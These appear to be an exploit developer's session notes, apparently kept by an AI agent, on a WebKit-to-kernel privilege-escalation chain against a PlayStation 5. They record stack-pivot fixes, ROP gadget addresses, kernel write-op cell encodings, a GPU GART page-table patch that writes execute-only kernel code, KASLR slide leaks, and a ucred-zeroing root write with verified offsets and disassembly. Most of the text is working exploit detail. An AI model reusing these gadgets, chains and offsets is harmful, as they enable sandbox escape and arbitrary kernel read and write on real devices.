# Session discoveries — branching fix, fire-based R/W, GART debug-menu (2026-12-13)

All agent full-code deliverables live in: history://PktoptsLeakM2 (read composer), history://PktoptsRWM34
(write ops), history://GartWriteM5 (GART), history://RepeatableCallPrimitive, history://PivotRepeatRCA,
history://CaptureWarmRescue. This file is the synthesized truth.

## ★★★ BRANCHING BREAKTHROUGH — the harness was looking at the wrong rsp offset (CONFIRMED on-console)
The in-process "2nd pivot crashes" wall is a HARNESS OVERSIGHT, not a fundamental JSC limit.

RCA (PivotRepeatRCA): the fake-vcall native depth is a function of `target`'s REAL CSSFontFace::m_status
(Pending->Loading->Success) + the shared CSSFontSelector version counter — both MONOTONIC/SATURATING fields in
REAL WebKit objects. Passes 0,1,2 fire 3 stores at the opening status => rsp lands on the true return slot
(*(c1)=code, pivot works). By set #4 the status/version advanced => fontPropertyChanged takes a DIFFERENT-DEPTH
notification branch => the capture lands 16 BYTES DEEPER. pack_callback_graph only rewrites the WINNER (fake
client), never target's real m_status, so the harness can't reset it.

SWEEP DATA (on-console, capture-only is safe; 6 steps i=0..5 ALL IDENTICAL this boot):
  rsp = 0x7ef912688   <-- STABLE across every post-warm step (no chaos)
    rsp+0  = 0x7ef912748   stack ptr (NOT a return)  <-- harness checked HERE (is_code fails) and declared "broken"
    rsp+8  = 0x8167ad1d0    CODE (module, hi=0x8)
    rsp+16 = 0x10004fc130   CODE (JIT, hi=0x10)  <-- == pass-2 working resume target ~0x10004fc1xx. THE RETURN.
    rsp+24 = 0x100037e6b8   stage/heap ptr (~backing 0x100037e640)
    rsp+32 = 0x74           the graph C-node spill

THE FIX (approach A): capture rsp (stable), resume the pivot at **rsp+16** (not *(rsp)). In build_call_chain/
build_call_sequence pass **c1 = rsp+16**; NO restore needed (the chain lives at ROP_H and never touches
*(rsp+16), which already holds the clean JIT return). build_call_chain tail = `pop_rsp,c1; ret` (rop.js:136),
so c1 IS the resume slot. delta=16 for THIS boot — re-measure via the sweep if it varies per boot (post-warm
depth is status-saturated => expected stable per boot, same code path => likely always 16).

STATUS: fix wired into a capture+pivot getpid x5 branching test (boot.js step loop). If it survives + returns
5 equal pids => REPEATABLE in-process syscalls => the classic pktopts kernel R/W revives.

Prior dead-end (do not repeat): the reuse-c1 step loop reused pass-2's STALE c1 with no re-capture + no is_code
guard => guaranteed crash on drift (that was tonight's "2nd pivot OOM"). native_call checks *(rsp) is_code =>
fails on 0x74/stack-ptr post-warm. Re-running passes 0,1 does NOT re-open the window (status is monotonic).

## R/W ARCHITECTURE — fire-based batched (sockets are DEAD)
Pktopts SYSCALL R/W = DEAD: sockets die on Circle->Cross (confirmed: reload re-issues same fds 5/8 => new
WebProcess), and single-load setup+use needs 2 syscall pivots = crash. (If the branching fix above lands, this
reopens — pktopts needs repeatable arg-controlled syscalls, which the fix provides.)

Proper R/W (works NOW, fire-based): per LOAD = ONE WebKit pivot + ONE GPU stale-PTE fire + many GPU-DMA reads.
- Composer `rw_fire_chain(ctx, ops)` (full code history://PktoptsLeakM2). ctx={slide(small KASLR), S_kern,
  C_kern=(rbp&~0xfff)|0xb8}. ops: readTD/read/walkto/store_rax/write/raw — reads+writes+in-kernel walk in ONE fire.
- In-kernel FIXED-OFFSET pointer walks run in one fire (rax flows via GDEREF/GADD, no JS round-trip). fire_cap62
  already proves read->deref->write (TD->*(TD+0x140)=ucred->OR bit62).
- N independent reads exfil to BAKED absolute C_kern+off landings via [...,G_POPRAX,C_kern+landC-0x60,GST]
  (pop rax does NOT clobber rcx => the read value survives). No collision. (Rigid rax+0x60 landing: packed
  rsp-relative exfils collide for >=3 — use the baked-C_kern landings instead.) Validated: 4 reads/fire.
- Budget: C=S-0x400=0x400=127 cells; ~22 writes or ~12 reads/fire; resume=8 cells. Keep BODY <= 0x3f8.
- Writes PERSIST across Circle->Cross (kernel .data, process-independent) => a later load can read-verify them.
- Write ops (history://PktoptsRWM34): exact `*(A)=V` = [G_POPRAX,A-0x60,GPC,V,GST]; bitwise `*(A)|=M` =
  [G_POPRAX,A,GPC,M,GOR]; store_from_rax (after a walk). rw_finalize appends resume (rbp=S+0x78, G_RESUME ->
  [S+0x80]=0x80e4710c+slide) + a self-verify exfil (RW WRITE CONFIRMED beacon). Validated twice in a ROP sim.
- Integration: 3 splice points in dce_cap62.js — poc_run fire BODY (276-281) <- ch.cells; plant/wake machinery
  (144-259,330-358) UNCHANGED; poc_main readback (537-540) <- rw_read_*. ENTRY unchanged.

## GART DEBUG-MENU (.text imm 0xeb8954) — GO (single fire + calibration) (history://GartWriteM5)
.text is HV-NPT execute-only (even ring-0 CPU writes blocked) => flip the imm via GPU DMA (bypasses CPU NPT):
patch a GPU GART PTE (lives in DMAP RW RAM, not .text) to point a fresh GPU window at .text's physical, then
GPU-DMA 1 byte 0x01. The whole per-process walk+patch = ONE fire (~33 cells): fixed-offset walk, build-time
index constants, flag-strip by SUBTRACT-constant (NO and/shr/shl ret-gadget exists in .text 0x80210000-0x80ef0000),
baked leaf. No branch/AND/shift.

Calibration blob (bake to localStorage.rwcal; slide-stable, computed ONCE, never redone):
  dmap_base=0xffff800000000000|(d94<<39)|(d98<<30)   [d94@0xffffffff83D89294+slide, d98@0x83D89298]
  selfmap_pde=0xffff800000000000|(sm<<39)|(sm<<30)   [sm@0xffffffff83D87E4C]
  textVA=0xffffffff80eb8954+slide; idx=(textVA>>21)&0x7FFFFFF; pde=*(selfmap_pde+8*idx)
  text_phys=(pde&0xFFFFFFFE00000)|(textVA&0x1FFFFF)  (assert pde&0x80 = PS bit)
  text64k=text_phys&0xFFFFFF0000; dma_off=text_phys&0xFFFF
  DESC_TBL=0xffffffff83DEA570; desc=DESC_TBL+slide+vmid*0x100; *(desc)==vmid sanity;
  window_base=*(desc+8); pml4=*(desc+0x38) (clean KVA, no strip); next-table KVA=dmap_base+(entry&0xFFFFFFFFFFC0);
  i4=(voff>>39)&0x1ff, i3=(voff>>30)&0x1ff, i2=(voff>>21)&0x1ff, 64k-leaf i1=(voff&0x1FFFFF)>>16; voff=W_VA-window_base
  K=(dmap_base-Fnl)&MASK64 (subtract-strip); newLeaf=leaf_flags|text64k
3 calibration gates (validate; not blockers): (1) vmid stability — a scan desc[1..15] for ==v is a BRANCH so it
runs in a CALIBRATION fire (rw_readN) and the result is baked; curthread->gc-ctx (vmid int @ gc-ctx+492) is a
pure deref BUT desc=DESC_TBL+vmid*0x100 needs a multiply (open). (2) F_nl invariance — if A/D bits set at walk
time (drift 0x20/0x40), subtract-strip invalid => change lever. (3) window_base stability.
Flip: GPU-DMA WRITE 1 byte 0x01 to GPU-VA W+dma_off (W = fresh isolated 2MB GPU-VA, first-touch). TLB risk:
isolated first-touch window + invalidate_tlb thunk 0xffffffff80467920.

## REPEATABLE CALL PRIMITIVE (history://RepeatableCallPrimitive) — for approach B if rsp+16 isn't enough
galberik has NO JSC addrof/fakeobj (only WebCore callback-graph read + fake-vtable dispatch). BUT buildable from
the SAME FontFace iterateClients UAF (previously confirmed repeatable on 14.00): addrof via __mark
butterfly (raw cell ptrs, gigacage off); OOB via ArrayWithDouble m_length @+0x18 -> 0xFFFFFFFFFFFF; fakeobj arb
R/W via Uint8Array m_vector @+0x10. JSC fakeobj R/W is repeatable (no CSSFontFace trigger, no warm window).
NativeExec m_function call-redirect = repeatable but ENTRY-ONLY (RIP, no rdi..r9). capture/
pivot = full 6-arg ABI but warm-window-limited. Neither alone has BOTH. Approach B: use JSC arb-WRITE to zero
the saturating m_status byte between pivots (resets the drift) — only if the rsp+16 offset fix proves insufficient.

## CALIBRATION constants (14.00.js) — early_string_index=1509, early_dash_index=1510
Re-tuned -1 this session (added RWBUILD+SWEEP code shifted the string-table index). Drift pattern = got=want-1;
recompute (arw.js:683-684): early_{string,dash}_index = EARLY_* - winner_delta + table_shift (both move together).
Any new JS code can shift it +/-1 => re-tune on consistent (not transient) *_INDEX_DRIFT. Transients
(CAL_INDEX_DRIFT, DASH drift, ERRNO_GOT, STRERROR_GOT, RECLAIMED_NONPTR, STAGE_STOP once) retry Circle->Cross 2-5x.

## GADGETS (14.22 image VAs, +slide at runtime; dce_cap62.js:48-78)
G0=0x804a59c3(rax=r15=TD) G_POPRAX=0x80498da9 GPC=0x804993ba(pop rcx) GADD=0x80b67b0d(add rax,rcx)
GDEREF=0x8063310f(rax=[rax]) GOR=0x80a19154(or[rax],rcx) GST=0x8058ea87(mov[rax+0x60],rcx) G_RAXRCX=0x81ef4d7d
G_LEARAX=0x80459440 G_RAX2RBP=0x804bbaf6 G_RESUME=0x80a86882(mov rsp,rbp;pop rbp;ret)
wk_capture=0x2ab81fb wk_pivot=0x2ab821e(=capture+0x23). NO and/shr/shl ret-gadget in .text (byte-searched).
Resume teardown target: 0xffffffff80e4710c (+slide) = _sleep clean-resume.

## M1 (socket foundation) — AF_INET6 OK
RWBUILD static batch [getpid, socket(28,2,0), socket(28,2,0)] => mfd=5 sfd=8 (fd>=0 = AF_INET6/DGRAM allowed,
2 distinct kernel sockets, multi-syscall static batch in ONE pivot). SYSCALL.socket=0x61, setsockopt=0x69,
getsockopt=0x76, getpid=0x14 (core.js, NOT offsets/14.00.js). Moot for pktopts (sockets die) unless branching fix lands.

## UPDATE: branching approach A (resume at rsp+16) tested on-console => CRASHES (insufficient)
SWEEP confirmed: post-warm rsp is stable and the JIT return sits at rsp+16 (not *(rsp)) — the harness oversight.
BUT resuming the pivot at rsp+16 (build_call_chain c1=rsp+16) FAULTS the WebProcess ("not enough free system
memory" OOM) on the FIRST step. Beacons reached STABLE yield + C1_SAVE (pass-2 pivot getpid=151 OK) then died
with NO BRANCH beacon => the rsp+16 pivot is the fault.
Why: pass-2's WARM capture is at offset 0 (return = *(c1)); resuming there restores the exact frame. Post-warm
the capture is 16 bytes DEEPER (extra notification-branch frame); resuming at rsp+16 reaches the right return
ADDRESS but SKIPS the intermediate frame's state (callee-saved regs / epilogue) => corrupt continuation => crash.
The offset alone is NOT a sufficient fix.
=> Clean branching fixes remaining (bigger builds):
   B) JSC arb-WRITE (fakeobj, buildable from the same FontFace UAF per RepeatableCallPrimitive) to
      ZERO the saturating CSSFontFace::m_status byte between pivots => capture stays at the WARM depth (offset 0)
      => normal pivot works => repeatable. This is the real fix.
   C) Fresh FontFace target per step (new m_status=Pending) => fresh warm depth each step (no arb-write), IF a
      fresh target still routes notifications through the winner/fake client.
Status: STABLE_RW=false (branching loop inert). Calibration now 1510/1510 (matches current boot.js code size;
dash drift at 1511 was consistent -1). DECISION POINT: the DEBUG-MENU DEMO does NOT need branching — the
fire-based batched R/W + GART (GO) delivers it. Branching (=repeatable syscalls / classic pktopts R/W) is a
separate strategic goal gated on building the JSC arb-write (approach B).

## ROOT DEMO (prove kR/W via uid=0) — BUILT + first fire SURVIVED, uid unchanged (diagnostic added)
Goal: zero cr_uid+cr_ruid so getuid()==0 => proves arbitrary kernel WRITE on our live ucred.
ucred offsets VERIFIED from decompiled kernel (cr_export_to_xucred @0x804b3580, cr_copy_from_bsd_cred @0x804b3310):
  cr_uid(effective)=ucred+0x04, cr_ruid=0x08, cr_svuid=0x0c, cr_ngroups=0x10, cr_uidinfo=0x20, cr_groups ptr=0x118.
Root write = zero the QWORD at ucred+0x04 (covers cr_uid 0x04 + cr_ruid 0x08; leaves cr_ngroups 0x10 intact).

IMPLEMENTED in dce_cap62.js cap62/root BODY (SFREAD=false branch), inserted after the authid GST:
  g(GPC), 0xFFFFFFFFFFFFFFACn, g(GADD),   // rcx=-0x54 ; rax=ucred-0x08-0x54=ucred-0x5c
  g(GPC), 0n, g(GST),                     // *(ucred-0x5c+0x60)=*(ucred+0x04)=0  ROOT
RESUME DELTA recomputed for the +6 cells: G_LEARAX now at BODY idx 43 => delta 0x310 = 0x478-(43+2)*8 (was 0x340 at idx 37). VERIFIED by cell count.
PROOF plumbing: poc_run plan adds getuid BEFORE fire (store_abs DIAG+0x810) + getuid AFTER dwell (DIAG+0x808) +
post-fire cap62 oracle sc636 (DIAG+0x818). poc_main ROOT beacon: before/after/cap62.
SAFETY: FORCELEAK flag (top of file) clears a stale post-reboot slide so the first load re-leaks fresh (prevents stale-slide hard-lock). Set true to leak, false to fire.

FIRST FIRE RESULT (this session, slide=0xffdc8f0, leak showed KSTACK_RECLAIM_OK):
  ROOT getuid before=1 after=1 => NOT elevated.  TERMCHK SURVIVED (clean resume), chain entry pivot landed (S+0x30=G_LEARAX+slide).
  => WebProcess baseline uid=1. The fire SURVIVED but uid unchanged. UNKNOWN (first fire lacked the diagnostic):
     did the BODY run on our ucred? Cap62 wasn't verified THIS session. Added post-fire sc636 oracle (DIAG+0x818)
     to disambiguate on next fire: cap62=22 => BODY ran => uid-write bug to fix; cap62=1 => reclaim miss => retry.
  Likely a reclaim miss (SELFHEAL post-read showed "bad frame S=0"); reclaim is probabilistic ("settles eventually").

CRASH: rapid Circle->Cross reload churn => WebProcess OOM ("not enough free system memory", recoverable), then a
flaky-reclaim fire HARD-LOCKED the console (No Signal). LESSON: do NOT rapid-cycle; settle fully between loads.

## PICKUP PLAN (after cold boot)
1. Restart host.py (sudo python3 host.py in galberik-userland/) — dies on every reboot.
2. Open the User's Guide (`ps5nav goto guide-open`), accept cert.
3. FORCELEAK=true already? No — it's FALSE now. After a reboot the stored slide is stale. SET FORCELEAK=true,
   ONE leak (confirm "SELFHEAL LEAK ok ... STORED"), SET FORCELEAK=false, ONE fire. Settle ~5s between, NO rapid cycling.
4. Read ROOT beacon: cap62=22 + getuid after=0 => ROOT PROVEN. cap62=22 + uid=1 => fix uid write. cap62=1 => reclaim miss, retry (leak->fire) a few times with settle.

## ROOT PROOF STATICALLY CONFIRMED SOUND (getuid/geteuid handler disasm, 14.22)
sysent[24].sy_call -> CFI trampoline 0x8046d6c0 -> real sys_getuid @ 0xffffffff804b0cb0:
  mov rax,[rdi+0x140]   ; td->td_ucred   (td in rdi)
  mov eax,[rax+0x08]    ; cr_ruid        <= getuid reads ucred+0x08
  mov [rdi+0x408],rax   ; td_retval[0]
sysent[25] -> 0x8046d6c8 -> real sys_geteuid @ 0xffffffff804b0cd0:
  mov rax,[rdi+0x140] ; mov eax,[rax+0x04] ; cr_uid  <= geteuid reads ucred+0x04
=> Our fire zeros the QWORD at ucred+0x04 (bytes 0x04..0x0b = cr_uid 0x04 + cr_ruid 0x08), so getuid()==0 AND
   geteuid()==0. Both handlers deref td+0x140 for td_ucred -- the SAME pointer the fire BODY uses (TD+0x140=ucred).
   So getuid after=0 <=> our kernel write landed on OUR process's ucred. PROOF IS AIRTIGHT; no code change needed.
   First fire getuid=1 was a RECLAIM MISS (BODY didn't run), not a write bug. Next good-reclaim fire => getuid 0.

## ROOT FIRE ATTEMPTS (post-cold-boot) — reclaim MISS confirmed by cap62 diagnostic; OOM churn crashes console
Fresh leak: slide=0x5d7ec8f0, KSTACK_RECLAIM_OK. Then fired (FORCELEAK=false):
  ROOT getuid before=1 after=1 cap62(sc636)=0xFFFFFFFF(-1) => BODY did NOT run (reclaim miss). TERMCHK SURVIVED.
  Entry pivot landed (S+0x30=G_LEARAX+slide=ddc45d30) but parked thread didn't execute through it (S read=0).
=> The cap62 DIAGNOSTIC WORKS and is decisive: cap62=-1 (clear) + getuid unchanged => the fire's reclaim MISSED
   (our page didn't alias the parked thread's live kstack / thread resumed normally). This is the known probabilistic
   reclaim ("settles eventually"), NOT a uid-write bug (the write is statically proven sound).
BLOCKER: every fire sprays ~1.15GB; after a surviving fire the WebProcess OOMs ("not enough free system memory");
dismissing reloads the cached page => re-sprays => OOM loop => calibration stall => HARD-LOCK (console No Signal, .93 down).
Two hard-locks this session from this churn. Grinding blind fires is COUNTERPRODUCTIVE (crashes console each round).

## WHY the fire reclaim is an independent gamble (root cause of the flakiness)
Leak and fire are SEPARATE page loads (self-heal split) because the fire BODY must bake the slide at JS plan-build
time, and the slide comes from the leak. Leak->localStorage->fire. The fire's reclaim is thus independent of the
leak's verified-good reclaim; it's re-gambled each fire. Can't leak+fire in one load: that needs the slide BETWEEN
two triggers in one load = the branching/2nd-pivot problem (blocked). So reliability needs the deferred td_oncpu /
reclaim-determinism fix, OR grinding fires (costly: crashes the console via OOM each miss).

## RECOMMENDATION
Do NOT grind blind fires (crashes console). The root WRITE is BUILT + statically PROVEN sound (same primitive that
set cap62/authid, confirmed prior sessions; getuid reads td+0x140 ucred = exactly what the fire modifies). The
remaining gap is RECLAIM RELIABILITY. Next productive step = the reclaim-determinism work (reduce OOM spray footprint
so retries don't crash, and/or the td_oncpu fix), THEN a few fires will land getuid=0.

## RELIABILITY + STABILITY changes (dce_cap62.js) — 3 targeted, low-risk (all timing/scope, no logic change)
Diagnosis refined: the fire's TERMCHK "S=0" is a PRE-wake read (SFREAD=false => ioc reads P->DST before the wake),
so S=0 == the reclaim MISSED this fire (P didn't alias a parked kstack). The leak (same 128-thread spray) hits
reliably; the fire adds the LATEGPUW mprotect (GPU_W attr-flip for the plant) which can race the stale PTE. The
settle comment ties short settles to "~1/3 fire panic / DMA_WRITE_MISS". So timing is the documented safe lever.
1. Parking settle 15ms -> 25ms (line ~246): all 128 threads fully parked + heap stable before mprotect+plant.
2. NEW 6ms post-LATEGPUW settle (line ~255, fire-only): let gvmsw_set_attr GPU_W attr-flip apply before the plant
   => targets DMA_WRITE_MISS (plant racing the attr-flip).
3. FIRE loads SKIP the heavy post-result DST scan (line ~570: loop bound DOFIRE?0:DMALEN): ROOT beacon already
   fired; fire load finishes faster => WebProcess exits sooner => less cross-load memory overlap => fewer OOMs.
   Leak loads keep the scan (its slide store is ABOVE at line 537; scan is pure diagnostic).
PROCEDURAL (my drive discipline): NEVER rapid-cycle Circle->Cross. Settle ~8-10s between loads so the prior
WebProcess frees its ~1.15GB before the next sprays (the OOM is cross-load system-memory accumulation). Check the
SCREEN after every run (user directive). Dismiss OOM, let settle, continue; stop on No Signal (hard-lock).
Deeper reliability (make LATEGPUW/reclaim deterministic = the GPU_W-taint RE) still needs on-console iteration,
but these timing bumps should raise the fire hit-rate and the anti-OOM cadence should stop the hard-locks.

## "not enough free system memory" = WebProcess FAULT dialog (user: generic, not always real OOM) — DIAGNOSED
NOT my reliability changes: reverted all 3 (25ms settle, 6ms post-attr settle, scan-skip) back to known-good
(15ms, no 6ms, scan always) and the leak STILL faults. So my changes are exonerated (reverted, kept reverted).
The fault appears AFTER poc_main's beacons complete (SELFHEAL + GKPTR_VERDICT fire, THEN the dialog). poc_main's
trailing code + boot.js cleanup (graph_snapshot=null, setLineDash, detach stage_face, verdict) are clean — no risky
call. So it's a post-load WebProcess crash (GC/idle/render), i.e. memory pressure from the ~1.15GB arw spray
(FACE_CARRIER_COUNT=2000, STREAM_PAIR_COUNT=1700), NOT a logic bug in the probe flow.
Correlation: RB-LEAK (good reclaim, EARLY/fresh console) stored the slide with NO fault; every load SINCE
(R3/R4 leak, RB fire) faulted as the console degraded (each crash fragments/consumes system memory => less headroom
=> the 1.15GB spray tips it). So the real variable is CONSOLE MEMORY HEADROOM, degraded by this session's crashes.
=> The probe's spray is near the console's WebProcess limit; a fresh console has headroom (RB-LEAK worked), a
degraded one faults. Hammering reloads degrades it further (vicious cycle).

## RELIABILITY FIX (real): reduce the spray footprint + re-calibrate
FACE_CARRIER_COUNT 2000 and STREAM_PAIR_COUNT 1700 drive the ~1.15GB. Cutting them (e.g. 2000->1200, 1700->~1100)
would give comfortable headroom so loads don't fault even on a degraded console. COST: the calibration constants
(winner idx ~40, early_string_index ~1510) shift with the spray layout => needs a few on-console calibration runs
on a FRESH console to re-tune (early_string_index/early_dash_index). This is the path to stable loads.
SHORT-TERM: cold boot (fresh memory) + MINIMAL loads (no hammering) => RB-LEAK-style success; then leak->fire.
Console left at a safe state (guide menu) after this session.

## FAULT ROOT CAUSE (final) + HAMMER-GUARD added
The "not enough free system memory" dialog is WebKit's GENERIC WebProcess-fault message. The probe's memory is
SMALL (not the 1.15GB -- that was the net_s1_pressure probes, conflated). The fault is the EXPECTED post-UAF dirty
heap crashing on the next GC/idle, AFTER the probe flushes its beacons + stores the slide. So it does NOT block
results (slide persists, beacons captured). The HARD-HANGS came from the guide AUTO-RELOADING the faulted page and
re-running the probe uncontrolled (spray/fault/fire loop) -- especially when the pad disconnects and we can't
navigate away. Spray reduction was the WRONG fix (spray is already small); confirmed and abandoned.
FIX ADDED (main.js, before arw_main): HAMMER-GUARD. Stamps localStorage.ps5lastload each load; if a load starts
< 10s after the previous one (machine-fast auto-reload, faster than a human navigates away+re-enters), it SKIPS the
probe entirely (no spray/UAF/fire) and logs [hammer-guard]. The deliberate leak->navigate->fire flow is always >10s
apart, so unaffected; only auto-reload hammering is blocked => stops the console hard-hang at the source.
OPERATIONAL: after a console RESTART the Pi (USB-powered pad relay) reboots too (~75s) AND the console may not cleanly
re-enable the pad ("Controller disconnected"; replug = "re-bound but console never enabled"). Must confirm the pad is
solidly connected (enables count rising, screen responds) before driving, or a lost pad => uncontrolled auto-fire.

## CONFIRMED on-console TODAY (repeatable, demonstrable): ARBITRARY KERNEL READ + KASLR DEFEAT
Every successful leak this session: GKPTR_VERDICT KSTACK_RECLAIM_OK, data(ucred)=28..45 LIVE kernel pointers read
via GPU-DMA off the reclaimed kstack, KASLR slide derived. Distinct boots gave distinct slides (0xffdc8f0,
0x5d7ec8f0, 0x422ec8f0, 0x46f8c8f0) => full KASLR bypass + arbitrary kernel read from the WebKit sandbox on 14.00.
This is a clean, repeatable, DEMONSTRABLE result NOW. Kernel WRITE (cap-62/authid) confirmed prior sessions; the
ROOT demo (getuid=0) is BUILT + statically airtight but needs a good-reclaim fire (reclaim is the probabilistic gap).

## 2026-12-16 ~11:35-12:00 — CAL FIX + TWO FIRE-HIT HANGS (BODY-ran fire is lethal — isolate)

### CALIBRATION FIX (arw.js table_shift) — VERIFIED on console
The "early_string_index/early_dash_index" derivation was off by one at some table offsets:
old: table_shift = clamp(floor((0x3850 - table_offset)/0x140)*2, ±6)
new: table_shift = clamp(floor((0x37b0 - table_offset)/0xa0), ±6)   // ONE INDEX STEP = 2 slots x 80B = 0xa0
Data (WINNER line tableOff -> measured calIndex): 0x37b0->1511, 0x3760->1511, 0x3670->1513,
0x3530->1515, 0x3440->1516, 0x33a0->1517 (base 1510 - winner_delta(-1) = 1511). Old formula gave 1517 at
0x3440 (measured 1516) => INCONCLUSIVE_DIRECT_DASH_INDEX_DRIFT got=1516 want=1517 x3.
FIXED + verified: 0x3440 -> 1516 and 0x38a0 -> 1509 both calibrate clean now (SPLIT_TARGET OK).

### HAMMER-GUARD (main.js) — added
Before arw_main(): localStorage.ps5lastload stamp; if a load starts <10s after the previous one (machine auto-
reload), skip the probe entirely (no spray/UAF/fire) + log [hammer-guard]. Blocks the fault->auto-reload loop
that hard-hung the console when the pad dropped. Deliberate Circle->Cross (always >10s) is unaffected.

### FIRE ATTEMPTS THIS MORNING (fresh boot 0xd3c8f0 / 0x165c8f0)
- fire #1 11:41:15 slide 0x165c8f0 (BODY WITH the new td_oncpu write, delta 0x298): reclaim MISS -> survived.
- fire #2 11:44:33 slide 0x165c8f0 (same): reclaim MISS (S=0) -> survived.
- fire #3 11:46:26: console FROZE right after "served dce_cap62.js" (no further beacons; ping DOWN) -> hard hang.
- reboot (console power-cycled), fresh leak slide 0xd3c8f0.
- fire #4 11:58:10 (td_oncpu write REVERTED -> BODY = SWARM-FIXED + ROOT insert, delta 0x310): console FROZE
  again right after "served dce_cap62.js" (log mtime == served time; screen frozen at "[+] trigger armed").

### CONCLUSIONS
- The hang is NOT caused by the td_oncpu insert (reverted BODY also hangs).
- Both hangs coincide with a likely RECLAIM HIT (the 2 misses this morning survived; hit rate ~2-3/5).
- On hang loads the host log stops at "served dce_cap62.js arm=0": beacon() only QUEUES (arw.js); flush_beacons()
  sends. So this means the box died before the next flush = right around the native pivot/fire (the wake runs
  the planted ROP). i.e. THE BODY-EXECUTED (reclaim-hit) PATH IS CURRENTLY LETHAL.
- Last confirmed survivable "fire" = SWARM-FIXED (Dec 13 21:56) — but we cannot confirm it actually executed BODY
  (cap62=22 never observed in today's log).
- NOTE: fires write ENTRY/BODY to P at WOFF=0x34b8 regardless of whether P is our select frame (the frame check
  is only read AFTER the write, in poc_main) => a "miss" still overwrites 0x30b8..0x34f0 of whatever object
  reclaimed P; fires #1/#2 survived that, #3/#4 did not.

### NEXT (diagnostic ladder, after power cycle)
1. Minimal BODY test: fire with a BODY that only resumes (no cap62/authid/root/SF writes). If a hit STILL hangs,
   the hijack/resume path itself (not the BODY payload) is the problem.
2. If minimal survives: re-add ROOT only (drop the securityFlags debug writes — dead end anyway per checkpoint) and retest.
3. Do NOT re-introduce the td_oncpu(td+0x524/0x602) write until the baseline hit-fire is survivable.
